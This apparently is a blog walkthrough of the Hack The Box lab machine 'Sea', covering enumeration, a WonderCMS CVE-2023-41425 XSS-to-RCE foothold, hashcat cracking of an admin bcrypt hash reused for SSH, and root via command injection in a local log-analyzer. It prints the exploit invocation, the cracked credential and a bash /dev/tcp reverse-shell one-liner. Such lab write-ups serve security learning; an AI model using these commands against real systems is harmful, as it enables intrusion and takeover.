---
title: "Hackthebox Sea Walkthrough"
description: "Hackthebox Sea Walkthrough"
date: 2026-11-07 08:40:22 +0530
categories: [Walkthrough]
tags: [hackthebox,Sea,Walkthrough,Linux]
image :
    path : /assets/img/sea/banner.png
---

- Sea is a Linux Easy Level Machine . the site runs WonderCMS with the bike theme , vulnerable to the CVE-2023-41425 XSS-to-RCE chain , i crack the admin bcrypt hash out of the database file to SSH as amay , and root falls to a command injection in an internal log-analyzer service running on localhost .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH and an Apache site .

```
$ nmap -sC -sV -p- 10.129.9.207 --min-rate=5000 -oN Sea.nmap

22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Sea - Home
```

- feroxbuster finds a `themes/bike` directory with a `version` file , which gives away that this is WonderCMS .

```
$ feroxbuster --url http://10.129.9.207/

301  http://10.129.9.207/themes/bike/
200  http://10.129.9.207/themes/bike/version
```

![](/assets/img/sea/20251220163018.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- WonderCMS 3.2.0 is vulnerable to `CVE-2023-41425` , a stored XSS in the module installer that chains into RCE . the contact form takes input that reaches the admin's browser , so i send the XSS payload and let the admin trigger it , which installs my reverse-shell module .

```
$ ./AUTO_CVE-2023-41425 http://sea.htb/loginURL 10.10.14.69 1234
[+] Sending XSS payload to http://sea.htb/contact.php...
[+] XSS payload sent.
```

- the payload fires and i get a shell as www-data .

- in the WonderCMS data directory there's a `database.js` holding the admin's bcrypt hash .

![](/assets/img/sea/20251220172457.png)

```
"password": "$2y$10$iOrk210RQSAzNCx6Vyq2X.aJ/D.GuE4jRIikYiWrD3TM/PjDnXm4q",
```

- hashcat cracks it against rockyou in seconds .

![](/assets/img/sea/20251220172743.png)

```
$ hashcat -m 3200 hash.txt rockyou.txt
...:mychemicalromance
```

- that password is reused for amay over SSH .

```
$ ssh amay@10.129.9.207
amay@sea:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- linpeas shows an internal service listening on `127.0.0.1:8080` . i forward it and find a small log-analyzer web app that takes a file path and an analyze action .

![](/assets/img/sea/20251220175344.png)

- the app just reflects command output back , which smells like command injection . slipping a shell command into the request confirms it runs as root .

![](/assets/img/sea/20251220180101.png)

- so i inject a bash reverse shell through the vulnerable parameter and catch it as root .

```
bash -c 'bash -i >& /dev/tcp/10.10.14.69/1238 0>&1'
bash-5.0# cat /root/root.txt
```

- Sea done . a WonderCMS XSS-to-RCE for the foothold , a cracked admin bcrypt hash reused over SSH , and a command injection in an internal root service for the final step .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
